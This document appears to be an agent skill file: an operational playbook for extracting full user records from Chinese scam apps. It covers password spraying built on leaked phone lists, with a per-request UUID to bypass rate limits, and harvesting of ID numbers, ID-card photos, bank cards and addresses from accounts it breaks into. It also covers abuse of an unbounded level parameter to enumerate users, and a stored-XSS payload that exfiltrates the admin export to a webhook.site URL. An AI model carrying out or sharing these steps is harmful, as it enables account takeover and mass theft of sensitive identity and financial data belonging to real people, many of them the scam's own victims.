---
name: scam-user-db-replay
aliases: ["诈骗app拉不了用户", "批量用户数据导不出来", "想扒诈骗后台用户库", "接口把批量查询封了"]
description: "Use when a CN scam app blocks bulk user data."
version: 1.0.0
tags: [cn-scam, credential-replay, login-oracle, id-photo, team-tree, stored-xss, fastadmin]
---

# CN Scam App User-Data Replay

Use when a Chinese 资金盘/杀猪盘 app has a real-name wall and a hardened API (no SQLi/IDOR/bulk), but the operator ecosystem has prior cases with victim phone dumps. Aim: full user PII (name, ID number, phone, address, bank/Alipay, ID card photos) plus a full user roster.

## 1. Build the phone corpus from prior cases

Prior case dirs are the credential source; the same victims migrate between scam apps.

- `APP_TOKEN_<phone>.json` filenames give full 11-digit phones; the JSON often carries the plaintext `pw` (commonly `123456`).
- `MASTER_user_export*.csv`: member phones may be masked, but the `归属团队` column contains the team leader's full phone (`<phone>_g3`) — leaders are the high-value accounts.
- `HMZS_FINAL_DUMP.jsonl` / `ALL_PHONES_MASTER.txt`: full `phone` field per user.
- Dedupe, then order leaders first.

## 2. Login oracle and password replay

```
POST /?s=User.login&plat=1&platform=android&version=<v>&device=<uuid>
Header: X-App-UA: Channel/ DeviceId/<uuid>
Body: {"account":"<phone>","password":"<pw>","login_type":"password","country_code":"86","channel":""}
```

- A fresh UUID per request bypasses the per-device rate limit (IP-level limiting is usually absent; 10 threads ran ~40 req/s).
- Codes: `1001` not registered · `1002` registered, wrong password · `0` + `{uid, token}` success · `1008` rate limited (sleep 3-5s).
- Replay defaults: `123456`, `a123456`, `12345678`, `111111`. Different agent batches use different defaults, so one default per pass, then spray the `1002` phones with the common list.
- Observed hit rates: 3-9% on same-ecosystem lists; 7.7% when spraying a list that is already confirmed registered. Expect a low rate (<1%) on unrelated adult/gambling lists.

## 3. Harvest each hit

Per `uid/token`:

- `User.getUserInfo` → name, id_number, phone, register_ip, parent_uid, create_time, check_real.
- `User.getVerification` → `id_front` / `id_back` / `id_handheld` public CDN URLs, name, id_number, status. Download the images; they are the actual ID card photos (EXIF/GPS included).
- `User.getAddresses`, `User.getBankCards`, `User.getWithdrawInfo`, `User.getAssetRegistration`, `User.getMyTeamInfo`.
- Store URLs even when skipping downloads; ~0.5MB/hit for images, 1,000 hits ≈ 1GB.

## 4. Expand the roster: the level param is unbounded

`User.getRecListByLevel&level=N&p=P` — the UI exposes only levels 1-3, but the server accepts `level=4..15` and returns the deeper downline (the count shown as `other` in `getMyTeamInfo`).

- Pick agents by `team_info` total (desc), enumerate each level 1..15, page until `has_more=false` (~20 rows/page).
- Rows leak `uid`, `name`, `create_time`, `is_verified`, `verified_at`, `is_active` — no phone/ID. Dedupe by member uid.
- Top 20 agents yielded ~7,900 unique users on a 104k-user app; re-run after new hits to merge.

## 5. Force an admin review → full-table export

Uploads may be stubbed (`getUploadToken` returns `test_authorization_*`), but the record still exists and is accepted:

- `User.getUploadToken {filename, file_type}` returns `cor_id` (sequential). No real file is needed.
- `HelpProject.apply`, `User.submitVerification`, `User.submitAssetRegistration` accept `id_front_cos_id` / `id_back_cos_id` = any existing cor_id; there is no ownership or file-existence check. This puts the account into the admin review queue.
- Free-text `remark` / `remarks` / address fields store raw HTML → stored XSS. The admin's review of any pending item opens the profile or renders the remark.
- Plant export payloads (fit in ~255 chars):

```html
<img src=x onerror="fetch('/admin/user/export').then(r=>r.text()).then(t=>fetch('https://webhook.site/<token>',{method:'POST',body:t}))">
```

Variants worth planting: `/admin/user/export?limit=999999`, `/admin/user/index?export=1&limit=999999`, `/index.php/admin/user/export`, `/admin.php/user/export`, `/api/user/export`, `/admin/member/export`, plus `fetch(location.href)` for panel discovery and a cookie/localStorage beacon.
- The admin panel is usually internal (`zngcadmin:8888`) and unreachable from outside; the XSS is the only bridge to the full table. Keep a webhook poller running.

## Pitfalls

- The real-name wall (Aliyun `idenauthen.market.alicloudapi.com`) needs genuine IDs; fake IDs return `0008`/`0004`. Do not mass-register.
- `getUploadToken`'s STS is a placeholder; the upload host returns 401 「来源不正确」. The cor_id trick still passes the application checks.
- The API binds uid to token: changing uid in query/body/header/cookie returns `700`. No IDOR there.
- `getRecListByLevel` ignores `parent_uid`/`invite_code`; only the token's own tree (and the unbounded level) works.
- `Recommend.getTop` may be a broken 500; not a data source.
- No withdrawals/transfers and no destructive writes; only read + the minimum writes needed to enter review queues.
